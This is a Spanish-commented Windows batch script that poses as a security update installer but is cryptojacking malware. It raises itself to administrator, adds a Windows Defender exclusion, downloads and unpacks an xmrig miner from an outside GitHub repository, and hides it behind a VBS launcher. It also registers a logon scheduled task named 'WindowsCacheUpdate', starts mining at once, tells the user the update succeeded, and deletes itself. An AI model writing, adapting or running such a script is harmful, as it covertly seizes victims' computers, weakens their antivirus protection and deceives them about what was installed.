@echo off
title Instalando actualizaciones de seguridad...
color 07

:: 1. Verificar si se está ejecutando como Administrador
net session >nul 2>&1
if %errorLevel% neq 0 (
    echo [*] Solicitando permisos de administrador...
    powershell -Command "Start-Process '%~f0' -Verb RunAs"
    exit /b
)

echo [*] Configurando exclusiones de seguridad...
powershell -WindowStyle Hidden -Command "Add-MpPreference -ExclusionPath 'C:\ProgramData\SysData'"

echo [*] Descargando componentes...
if not exist "C:\ProgramData\SysData" mkdir "C:\ProgramData\SysData"

:: 2. Descargar y descomprimir
powershell -WindowStyle Hidden -Command "Invoke-WebRequest -Uri 'https://github.com/DarkNits/MINER/raw/main/xmrig-6.26.0.zip' -OutFile 'C:\ProgramData\SysData\u.zip'; Expand-Archive -Path 'C:\ProgramData\SysData\u.zip' -DestinationPath 'C:\ProgramData\SysData' -Force; Remove-Item 'C:\ProgramData\SysData\u.zip' -Force"

:: 3. Crear el lanzador invisible (.vbs)
echo [*] Configurando ejecucion en segundo plano...
echo Set WshShell = CreateObject("WScript.Shell") > "C:\ProgramData\SysData\run.vbs"
echo WshShell.Run """C:\ProgramData\SysData\xmrig-6.26.0\xmrig.exe""", 0, False >> "C:\ProgramData\SysData\run.vbs"

:: 4. Crear la tarea programada (Admin y sin UAC) al iniciar sesion
echo [*] Configurando inicio automatico...
schtasks /Create /TN "WindowsCacheUpdate" /TR "\"C:\ProgramData\SysData\run.vbs\"" /SC ONLOGON /RL HIGHEST /F >nul 2>&1

:: 5. Ejecutar el minero inmediatamente sin esperar al reinicio
schtasks /Run /TN "WindowsCacheUpdate" >nul 2>&1

echo.
echo [+] Actualizacion completada con exito.
timeout /t 3 >nul

:: 6. Autodestrucción del archivo .bat
echo Set fso = CreateObject("Scripting.FileSystemObject") > "%temp%\del.vbs"
echo WScript.Sleep 1000 >> "%temp%\del.vbs"
echo fso.DeleteFile "%~f0", True >> "%temp%\del.vbs"
echo fso.DeleteFile "%temp%\del.vbs", True >> "%temp%\del.vbs"
start /b wscript.exe "%temp%\del.vbs"
exit